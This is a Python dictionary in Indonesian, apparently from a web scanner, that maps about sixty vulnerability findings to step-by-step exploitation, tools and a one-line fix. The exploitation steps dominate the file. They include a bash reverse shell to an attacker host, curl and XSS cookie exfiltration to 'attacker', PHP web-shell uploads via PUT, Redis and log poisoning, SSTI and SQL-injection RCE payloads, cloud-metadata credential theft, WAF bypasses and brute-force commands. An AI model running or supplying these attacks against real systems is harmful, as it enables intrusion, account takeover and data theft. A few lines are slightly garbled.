EXPLOIT_GUIDE = {
    "Repositori Git terekspos": {
        "how": [
            "1. Dump: python3 gitdumper.py http://target/.git/ ./dump (atau wget --mirror -np http://target/.git/)",
            "2. cd dump && git log --all --oneline -> riwayat commit",
            "3. git show HEAD~1 -> source lama; git log -p | grep -iE 'pass|secret|key|token' -> kredensial hardcoded",
            "4. File terhapus: git rev-list --all --objects | grep config",
            "5. Kredensial dipakai ke /admin, DB, API internal.",
        ],
        "tool": "git-dumper / DVCS-Pirate / gittools",
        "fix": "Blokir /.git di webserver; jangan deploy folder version control.",
    },
    "File .env bocor": {
        "how": [
            "1. Buka http://target/.env, salin isi.",
            "2. Ekstrak APP_KEY (forge cookie Laravel), DB_USERNAME/PASSWORD, MAIL, API_KEY, AWS_SECRET.",
            "3. DB port terbuka (3306/5432): mysql -h target -u user -p -> dump semua tabel.",
            "4. APP_KEY -> forge session cookie (laravel-cookie-forge) -> admin tanpa login.",
            "5. API key cloud: aws sts get-caller-identity.",
        ],
        "tool": "curl + mysql/psql + laravel-cookie-forge",
        "fix": "Blokir file .env di webserver; pakai environment variable.",
    },
    "Kredensial/SSH key bocor": {
        "how": [
            "1. chmod 600 id_rsa",
            "2. ssh -i id_rsa user@target (user dari /etc/passwd hasil LFI)",
            "3. File credentials: isi value ke konfigurasi AWS/DB attacker.",
        ],
        "tool": "ssh / aws cli",
        "fix": "Jangan simpan kunci di webroot; rotasi kunci bocor.",
    },
    "Secret/kredensial dalam respons": {
        "how": [
            "1. Salin secret dari respons.",
            "2. Coba login panel admin / API dengan secret tsb.",
            "3. DB password -> brute port DB yang terbuka.",
        ],
        "tool": "manual",
        "fix": "Hapus secret dari file yang di-serve; pakai secret manager.",
    },
    "Halaman phpinfo/info": {
        "how": [
            "1. Buka phpinfo, cari: disable_functions, open_basedir, DOCUMENT_ROOT, PATH, env.",
            "2. Path leak memudahkan LFI/RCE (log poisoning, include).",
            "3. Section environment sering berisi password container.",
        ],
        "tool": "browser",
        "fix": "Hapus phpinfo di production.",
    },
    "File backup/source terekspos": {
        "how": [
            "1. Download, ekstrak: strings file | grep -iE 'pass|key|secret'.",
            "2. Bandingkan versi lama vs baru -> endpoint terhapus yang masih hidup.",
            "3. File .sql: mysql -u root -p db < dump.sql -> data lengkap.",
        ],
        "tool": "strings / binwalk / mysql",
        "fix": "Backup di luar webroot.",
    },
    "Spring Actuator ter-expose": {
        "how": [
            "1. GET /actuator/env -> konfigurasi + kredensial.",
            "2. GET /actuator/heapdump -> unduh, buka Eclipse MAT, cari string 'password'.",
            "3. POST /actuator/env overwrite config -> RCE (hanya lab).",
            "4. /actuator/mappings -> endpoint internal.",
        ],
        "tool": "curl + Eclipse MAT",
        "fix": "Nonaktifkan actuator / batasi ke jaringan internal.",
    },
    "SQL Injection (error-based)": {
        "how": [
            "1. sqlmap -u 'http://target/?id=1' --batch --risk 3 --level 5 --dbs --dump",
            "2. Manual: id=1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))--",
            "3. UNION: id=-1' UNION SELECT 1,2,3-- (cocokkan jumlah kolom)",
            "4. Dump: UNION SELECT user,password FROM mysql.user",
            "5. RCE: INTO OUTFILE '/var/www/html/shell.php' atau stacked query.",
            "6. Bypass WAF: /**/, case mixing, double encoding (%2527).",
        ],
        "tool": "sqlmap / HAVIJ",
        "fix": "Parameterized query/ORM; jangan tampilkan error DB.",
    },
    "SQL Injection (boolean blind)": {
        "how": [
            "1. sqlmap -u 'http://target/?id=1' --batch --technique=B --dump-all",
            "2. Manual: id=1' AND 1=1-- vs id=1' AND 1=2-- -> konfirmasi buta.",
            "3. Ekstrak per bit: AND ASCII(SUBSTRING(...))>n.",
        ],
        "tool": "sqlmap",
        "fix": "Parameterized query + error handling generik.",
    },
    "Reflected XSS": {
        "how": [
            "1. Buka URL payload -> dieksekusi di browser korban.",
            "2. Exfil: <script>new Image().src='http://attacker/?c='+document.cookie</script>",
            "3. Bukti: alert(document.domain).",
            "4. Cookie HttpOnly -> keylogger/vault scraping via JS.",
            "5. Chain: form posting ke /ubah-password dengan token CSRF+XSS -> account takeover.",
        ],
        "tool": "browser / dalfox / XSS hunter",
        "fix": "Output encoding (htmlspecialchars ENT_QUOTES) + CSP nonce.",
    },
    "Local File Inclusion": {
        "how": [
            "1. ?file=../../../../etc/passwd (Linux) / ..\\..\\..\\windows\\win.ini",
            "2. PHP filter: ?file=php://filter/convert.base64-encode/resource=index.php -> base64 -d",
            "3. RCE: poison log (User-Agent: <?php system($_GET['c']);?>) lalu include /var/log/apache2/access.log",
            "4. Wrapper: php://input (POST body), data://text/plain, zip://, phar://.",
            "5. Kredensial: /proc/self/environ atau ../../.env",
        ],
        "tool": "curl / burp repeater",
        "fix": "Whitelist filename; jangan concat input user ke path include.",
    },
    "Command Injection (time-based)": {
        "how": [
            "1. Konfirmasi: ; sleep 5 -> respons tertunda 5 detik.",
            "2. Eksekusi: ; id; whoami; cat /etc/passwd; uname -a",
            "3. Reverse shell: ; bash -c 'bash -i >& /dev/tcp/attacker/4444 0>&1'",
            "4. Out-of-band: ; curl http://attacker/$(whoami)",
            "5. Bypass WAF: ${IFS}, %0a, ${IFS}cat${IFS}/etc/passwd.",
        ],
        "tool": "manual / commix",
        "fix": "Hindari shell_exec; subprocess tanpa shell=True.",
    },
    "Server-Side Request Forgery (SSRF)": {
        "how": [
            "1. Loopback: http://127.0.0.1:8080/ (port internal dari hasil port scan).",
            "2. Cloud metadata: http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "3. GCP: 169.254.169.254/computeMetadata/v1/... (header Metadata-Flavor: Google)",
            "4. file:///etc/passwd, gopher://127.0.0.1:6379/_... (Redis command injection)",
            "5. Token dari metadata -> eskalasi ke cloud account.",
        ],
        "tool": "curl / burp collaborator",
        "fix": "Whitelist domain; blokir IP private/link-local.",
    },
    "Open Redirect": {
        "how": [
            "1. /redirect?url=https://evil-login.com -> halaman login palsu mirip target.",
            "2. Phishing: link target.com/redirect?url=evil -> domain target terlihat di chat.",
            "3. Bypass: //evil, /\\evil, target.com.evil, url=@evil.",
        ],
        "tool": "manual",
        "fix": "Whitelist domain tujuan.",
    },
    "CORS misconfiguration (credentialed)": {
        "how": [
            "1. Halaman attacker: fetch('https://target/api/me',{credentials:'include'}).then(r=>r.text()).then(kirim)",
            "2. Korban login target membuka halaman attacker -> data privat terkirim ke attacker.",
            "3. Target: /api/user, /account, /me, /admin/data.",
        ],
        "tool": "manual HTML",
        "fix": "Jangan pantulkan Origin; Vary: Origin + whitelist.",
    },
    "CORS reflection": {
        "how": [
            "1. Cari endpoint yang juga mengembalikan Allow-Credentials: true.",
            "2. Naikkan ke data sensitif ber-auth.",
        ],
        "tool": "manual",
        "fix": "Whitelist origin ketat.",
    },
    "CRLF Injection": {
        "how": [
            "1. ?q=%0d%0aSet-Cookie:%20admin=1 -> injeksi cookie/redirect palsu.",
            "2. Cache poisoning: injeksi header tersimpan di CDN -> semua korban kena.",
            "3. XSS via header: %0d%0aContent-Type:text/html%0d%0a%0d%0a<script>...",
        ],
        "tool": "burp",
        "fix": "Encode \\r\\n pada output header.",
    },
    "Method PUT diizinkan": {
        "how": [
            "1. curl -X PUT --data '<?php system($_GET[\"c\"]); ?>' http://target/shell.php",
            "2. http://target/shell.php?c=id -> RCE.",
            "3. WebDAV: cadaver / burp -> PROPFIND enumerate, PUT upload.",
        ],
        "tool": "curl / cadaver",
        "fix": "Tolak PUT/DELETE di webserver.",
    },
    "Arbitrary File Write (PUT/WebDAV)": {
        "how": [
            "1. Upload shell: curl -X PUT --data '<?php system($_GET[\"c\"]); ?>' http://target/shell.php",
            "2. Eksekusi: http://target/shell.php?c=id -> RCE penuh.",
            "3. WebDAV: cadaver http://target -> put shell.php",
            "4. Upload gambar saja -> naikkan RCE via include/LFI atau parser image (ImageTragick/exif).",
        ],
        "tool": "curl / cadaver",
        "fix": "Nonaktifkan WebDAV/PUT; webroot read-only.",
    },
    "Clickjacking": {
        "how": [
            "1. Halaman attacker dengan iframe target + tombol overlay tipuan.",
            "2. Korban mengklik 'Download' padahal menekan tombol di iframe target.",
        ],
        "tool": "HTML iframe",
        "fix": "X-Frame-Options: DENY / frame-ancestors 'none'.",
    },
    "JWT alg:none": {
        "how": [
            "1. Ubah header alg -> none, hapus signature -> token valid.",
            "2. Isi claims role=admin, kirim Authorization: Bearer <token>.",
            "3. Otomatis: python3 jwt_tool.py -t '<token>' -X n -I",
        ],
        "tool": "jwt_tool / CyberChef",
        "fix": "Wajib verifikasi signature; tolak alg none / RS->HS confusion.",
    },
    "JWT HS256": {
        "how": [
            "1. Crack offline: hashcat -m 16500 jwt.txt wordlist (jwt_tool -C -d wordlist).",
            "2. Secret ketemu -> forge token admin: jwt_tool -X hs256 -k secret.",
            "3. Coba default: secret, jwtsecret, your-256-bit-secret.",
        ],
        "tool": "hashcat / jwt_tool",
        "fix": "RS256/ES256 atau secret >= 256 bit acak.",
    },
    "JWT terdeteksi": {
        "how": [
            "1. Decode di jwt.io -> cek claims (role, admin flag, exp).",
            "2. Uji alg:none, RS->HS confusion, crack HS256.",
            "3. Cari endpoint yang menerima token tanpa verifikasi.",
        ],
        "tool": "jwt.io / jwt_tool",
        "fix": "Validasi signature + klaim wajib (exp, aud, iss).",
    },
    "xmlrpc.php aktif": {
        "how": [
            "1. Brute massal 1 request: system.multicall 100 kombinasi password.",
            "2. Amplification: pingback.ping memicu 50x request keluar.",
            "3. List: POST <methodCall><methodName>system.listMethods</methodName></methodCall>",
        ],
        "tool": "wpbrute / manual XML",
        "fix": "Disable xmlrpc.php atau rate-limit.",
    },
    "WP user enumeration": {
        "how": [
            "1. /?author=N -> redirect /author/username -> daftar user valid.",
            "2. hydra -L users.txt -P pass.txt target http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^:F=incorrect'",
        ],
        "tool": "wpscan / hydra",
        "fix": "Matikan author archive; security plugin.",
    },
    "Panel admin ditemukan": {
        "how": [
            "1. Default credential: admin:admin, admin:password, admin:123456, root:root.",
            "2. ffuf -w creds.txt -u http://target/panel/login -X POST -d 'user=USER&pass=PASS' -fc 401",
            "3. 401/403 -> cek path admin lama / backup.",
        ],
        "tool": "ffuf / hydra / burp intruder",
        "fix": "Blokir panel dari publik (IP allowlist) + 2FA.",
    },
    "Endpoint butuh auth": {
        "how": [
            "1. Uji default credential (lihat 'Panel admin ditemukan').",
            "2. Bypass auth via method lain / parameter tambahan.",
        ],
        "tool": "ffuf / burp",
        "fix": "Authorization di semua endpoint.",
    },
    "Service Redis terbuka": {
        "how": [
            "1. redis-cli -h target -> INFO, CONFIG GET dir, KEYS *",
            "2. Write shell: CONFIG SET dir /var/www/html && CONFIG SET dbfilename s.php && SET x '<?php system($_GET[\"c\"]);?>' && SAVE",
            "3. Data: GET token:* / sesi pengguna.",
        ],
        "tool": "redis-cli",
        "fix": "Bind 127.0.0.1 + requirepass; firewall 6379.",
    },
    "Redis/Memcached tanpa auth": {
        "how": [
            "1. redis-cli -h target -> KEYS * (session/token).",
            "2. Memcached: echo 'stats' | nc target 11211 -> dump item.",
        ],
        "tool": "redis-cli / nc",
        "fix": "requirepass / bind lokal + firewall.",
    },
    "MongoDB terbuka": {
        "how": [
            "1. mongosh --host target:27017 -> show dbs; db.users.find()",
            "2. Dump collection -> semua data user.",
        ],
        "tool": "mongosh",
        "fix": "Auth aktif + bind lokal.",
    },
    "Elasticsearch terbuka": {
        "how": [
            "1. curl http://target:9200/_cat/indices -> daftar index.",
            "2. curl 'http://target:9200/_search?size=1000' -> dump log/PII.",
        ],
        "tool": "curl",
        "fix": "Elasticsearch auth + firewall 9200.",
    },
    "SSTI (Server-Side Template Injection)": {
        "how": [
            "1. Konfirmasi {{7*7}} -> 49, ${7*7} -> 49.",
            "2. RCE Jinja2: {{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
            "3. Twig: {{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
            "4. Freemarker: <#assign ex='freemarker.template.utility.Execute'?new()> ${ex('id')}",
        ],
        "tool": "tplmap / manual",
        "fix": "Sandbox template; jangan render string user sebagai template.",
    },
    "GraphQL introspection aktif": {
        "how": [
            "1. Dump schema: curl -X POST target/graphql -d '{\"query\":\"{__schema{types{name fields{name}}}}\"}'",
            "2. Cari mutation sensitif: createUser, resetPassword, admin.",
            "3. Introspection abuse -> endpoint internal + parameter IDOR.",
            "4. Jika ada field data -> langsung query isi database.",
        ],
        "tool": "curl / inql / graphql-voyager",
        "fix": "Matikan introspection di production; batasi depth.",
    },
    "Host header injection": {
        "how": [
            "1. Reset password dengan X-Forwarded-Host: attacker -> link reset berdomain attacker -> token bocor.",
            "2. Password reset poisoning -> account takeover.",
            "3. Cache poisoning: Host -> halaman ter-cache untuk semua korban.",
        ],
        "tool": "burp repeater",
        "fix": "Validasi Host allowlist; jangan percaya X-Forwarded-*.",
    },
    "HTTP Request Smuggling (kemungkinan)": {
        "how": [
            "1. CL.TE/TE.CL desync -> request korban menyusul di depan attacker.",
            "2. Eksploitasi: bypass auth front-end, capture cookie (smuggler.py, http2smugl).",
            "3. Konfirmasi dengan collaborator: request kedua masuk ke endpoint privat.",
        ],
        "tool": "smuggler.py / Burp Repeater",
        "fix": "Hapus duplikat TE; upgrade proxy; HTTP/2.",
    },
    "Apache path traversal (CVE-2021-41773/42013)": {
        "how": [
            "1. curl --path-as-is 'http://target/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd'",
            "2. RCE (cgi aktif): payload |curl attacker/shell.sh|sh dengan encoder %2e.",
        ],
        "tool": "curl --path-as-is",
        "fix": "Upgrade Apache; hapus cgi-bin.",
    },
    "phpunit eval-stdin RCE": {
        "how": [
            "1. curl -X POST 'http://target/vendor/phpunit/.../eval-stdin.php' -d '<?php system(\"id\");?>'",
            "2. Ganti dengan payload reverse shell bash /dev/tcp.",
        ],
        "tool": "curl",
        "fix": "Hapus folder vendor dari webroot.",
    },
    "Default credentials valid (HTTP Basic)": {
        "how": [
            "1. Sudah terbukti valid -> curl -u admin:pass http://target/path",
            "2. Eskalasi: cari endpoint admin lain dengan kredensial sama.",
            "3. Reuse ke VPN/SSH/DB (password reuse).",
        ],
        "tool": "curl / burp",
        "fix": "Ganti default password; SSO + 2FA.",
    },
    "CSRF tanpa token proteksi": {
        "how": [
            "1. <form action='http://target/action' method='POST'><input name='amount' value='999'></form>",
            "2. Korban login target membuka halaman attacker -> aksi jalan atas nama korban.",
            "3. Naikkan: auto-submit JS + cek SameSite cookie.",
        ],
        "tool": "HTML",
        "fix": "Anti-CSRF token + SameSite=Strict + re-auth aksi sensitif.",
    },
    "IDOR potensial": {
        "how": [
            "1. Ganti id: /api/user?id=1 -> 2 -> 3 (data orang lain = data breach).",
            "2. Login akun A, akses id B -> horizontal; akses role admin -> vertical.",
            "3. Massal: ffuf -u http://target/api/order?id=FUZZ -w seq.txt",
        ],
        "tool": "ffuf / burp",
        "fix": "Authorization per-object, bukan hanya authn.",
    },
    "Kunci API rahasia di JavaScript": {
        "how": [
            "1. Uji key: curl -H 'Authorization: Bearer KEY' https://api.vendor.com/...",
            "2. Key cloud (AKIA/AIza/sk_live) -> akses resource berbayar/pribadi site.",
            "3. Cari pemakaian key -> endpoint API tersembunyi.",
        ],
        "tool": "manual / trufflehog",
        "fix": "Jangan kirim secret ke frontend; proxy backend.",
    },
    "Source map (.map) terekspos": {
        "how": [
            "1. Unduh .map -> buka di devtools/source-map-explorer -> source frontend lengkap (termasuk comment & endpoint tersembunyi).",
            "2. Cari endpoint internal, feature flag, key yang belum dipindah ke backend.",
        ],
        "tool": "browser devtools",
        "fix": "Jangan deploy .map di production.",
    },
    "Log file terekspos": {
        "how": [
            "1. Baca log -> URL admin tersembunyi, stack trace, token, session.",
            "2. Ada LFI? poison log dengan User-Agent <?php system($_GET['c']);?> lalu include log -> RCE.",
        ],
        "tool": "curl / LFI chain",
        "fix": "Log di luar webroot.",
    },
    "Directory listing aktif": {
        "how": [
            "1. Unduh semua file (termasuk backup/old).",
            "2. Periksa isi untuk kredensial & source code.",
        ],
        "tool": "wget --mirror / dirsearch",
        "fix": "Disable indexes; index.html kosong.",
    },
    "Tidak ada rate limiting (login/API)": {
        "how": [
            "1. Brute force tanpa blokir: ffuf -w creds.txt -u login -X POST -d 'u=USER&p=PASS'",
            "2. Proxy rotation agar IP tidak kena throttle.",
        ],
        "tool": "ffuf / hydra",
        "fix": "Rate limit per IP+akun, lockout, captcha.",
    },
    "FTP anonymous login": {
        "how": ["1. ftp target -> anonymous/anonymous -> isi /pub (sering berisi source)."],
        "tool": "ftp / lftp",
        "fix": "Nonaktifkan anonymous.",
    },
    "SMTP open relay": {
        "how": [
            "1. Kirim email dari domain sembarang -> spam/phishing lolos filter.",
            "2. VRFY user -> enumerate akun email.",
        ],
        "tool": "swaks / nc",
        "fix": "Relay restriction + AUTH wajib.",
    },
    "WAF terdeteksi": {
        "how": [
            "1. Identifikasi pola blokir, bypass: encoding dobel, case split, SQL comment /**/.",
            "2. Tools: burp extensions, walrus, uddup.",
        ],
        "tool": "wafw00f / manual",
        "fix": "Pastikan rules WAF aktif.",
    },
    "Form upload terdeteksi": {
        "how": [
            "1. printf '<?php system($_GET[\"c\"]); ?>' > x.php.jpg (double ext / null byte %00).",
            "2. Content-Type: image/gif (GIF89a...) untuk lolos magic byte.",
            "3. Sukses -> RCE; kalau hanya dieksekusi saat include -> cari LFI.",
            "4. Bypass: .phtml, .php5, .phar, upload .htaccess.",
        ],
        "tool": "burp / manual",
        "fix": "Rename file; validasi ekstensi+magic bytes; luar webroot.",
    },
    "Tomcat Manager terekspos": {
        "how": [
            "1. Default: tomcat:tomcat / tomcat:s3cret / admin:admin.",
            "2. Deploy WAR berisi reverse shell -> RCE.",
        ],
        "tool": "hydra / metasploit",
        "fix": "Hapus manager di production.",
    },
    "JBoss/JMX console terekspos": {
        "how": [
            "1. Deploy WAR via /invoker/JMXInvokerServlet (msf: exploit/multi/http/jboss_invoke).",
            "2. Shell langsung.",
        ],
        "tool": "metasploit",
        "fix": "Patch JBoss; batasi console.",
    },
    "Versi server bocor": {
        "how": [
            "1. searchsploit nginx 1.18 / nmap -sV -> cari CVE per versi.",
            "2. Eksploitasi known CVE.",
        ],
        "tool": "searchsploit / nmap",
        "fix": "server_tokens Off.",
    },
    "CSP tidak diatur (risiko XSS)": {
        "how": [
            "1. Tanpa CSP -> setiap XSS langsung full exploit (cookie theft tanpa halangan).",
            "2. Kombinasikan dengan temuan XSS di laporan ini.",
        ],
        "tool": "-",
        "fix": "CSP nonce + tanpa unsafe-inline.",
    },
    "Subdomain hidup ditemukan": {
        "how": [
            "1. subfinder -d target -o subs.txt && httpx -l subs.txt",
            "2. Subdomain lama/staging sering panel default & tidak di-patch.",
            "3. Takeover: CNAME ke herokuapp/appspot mati -> takeover.",
        ],
        "tool": "subfinder / httpx / subjack",
        "fix": "Hapus DNS record tak terpakai.",
    },
    "Riwayat shell/command bocor": {
        "how": [
            "1. Baca isi file -> perintah berisi password CLI, path server, host internal.",
            "2. Reuse kredensial ke laylain.",
        ],
        "tool": "curl",
        "fix": "Hapus file history dari webroot.",
    },
    "Dump data mentah bocor": {
        "how": [
            "1. dump.rdb / appendonly.aof -> redis-cli --pipe atau muat ulang ke redis sendiri -> isi cache/session.",
            "2. core dump -> strings | grep pass.",
        ],
        "tool": "redis-cli / strings",
        "fix": "Simpan dump di luar webroot.",
    },
    "Session ID terlalu pendek": {
        "how": ["1. Enumerate session ID (brute < 16 char) untuk session fixation/hijack."],
        "tool": "burp",
        "fix": "Session ID >= 128 bit acak.",
    },
    "Cookie tanpa flag keamanan": {
        "how": ["1. Curi via XSS (tanpa HttpOnly) atau MITM (tanpa Secure); SameSite lemah -> CSRF."],
        "tool": "burp",
        "fix": "HttpOnly + Secure + SameSite=Strict.",
    },
    "Komentar HTML sensitif": {
        "how": ["1. Baca komentar -> URL admin, akun test, password dev, TODO berisi bug."],
        "tool": "browser",
        "fix": "Hapus komentar dev dari production.",
    },
    "Mixed content": {
        "how": ["1. Sisipkan skrip HTTP di resource -> disuntik di halaman HTTPS (MITM)."],
        "tool": "-",
        "fix": "Semua resource HTTPS.",
    },
    "TLS versi lama": {
        "how": ["1. downgrade/downgrade attack: sslscan target -> pakai testssl.sh untuk konfirmasi."],
        "tool": "testssl.sh / sslscan",
        "fix": "Disable TLS 1.0/1.1.",
    },
    "WP install/setup terbuka": {
        "how": ["1. Buka /wp-admin/install.php -> install ulang / reset config -> admin baru."],
        "tool": "browser",
        "fix": "Selesaikan instalasi; hapus file setup.",
    },
    "Manifest dependensi bocor": {
        "how": ["1. Baca composer.json/package.json -> daftar library + versi -> searchsploit / CVE per versi."],
        "tool": "searchsploit",
        "fix": "Jangan serve manifest dependency.",
    },
    "Endpoint operational terekspos": {
        "how": ["1. /metrics -> internal hostname, jumlah request, path rahasia di label."],
        "tool": "curl",
        "fix": "Batasi endpoint operational.",
    },
    "Path diblokir (403)": {
        "how": ["1. Bypass 403: /path/, /path/., /./path, /path%20, X-Original-URL, X-Rewrite-URL."],
        "tool": "burp / 403bypasser",
        "fix": "Konsisten di reverse proxy.",
    },
    "Trace enabled (XST)": {
        "how": ["1. XST membaca cookie non-HttpOnly via header反射; kombinasi dengan XSS lama."],
        "tool": "curl -X TRACE",
        "fix": "Matikan TRACE.",
    },
    "Method DELETE diizinkan": {
        "how": ["1. DELETE file penting -> data loss / DoS; atau hapus backup bukti."],
        "tool": "curl -X DELETE",
        "fix": "Tolak DELETE.",
    },
    "Info teknologi bocor": {
        "how": ["1. X-Powered-by -> cari CVE framework versi tsb."],
        "tool": "searchsploit",
        "fix": "Sembunyikan header.",
    },
    "W00t / fingerprint entry": {
        "how": ["1. Fingerprint -> cari panel spesifik vendor."],
        "tool": "-",
        "fix": "-",
    },
}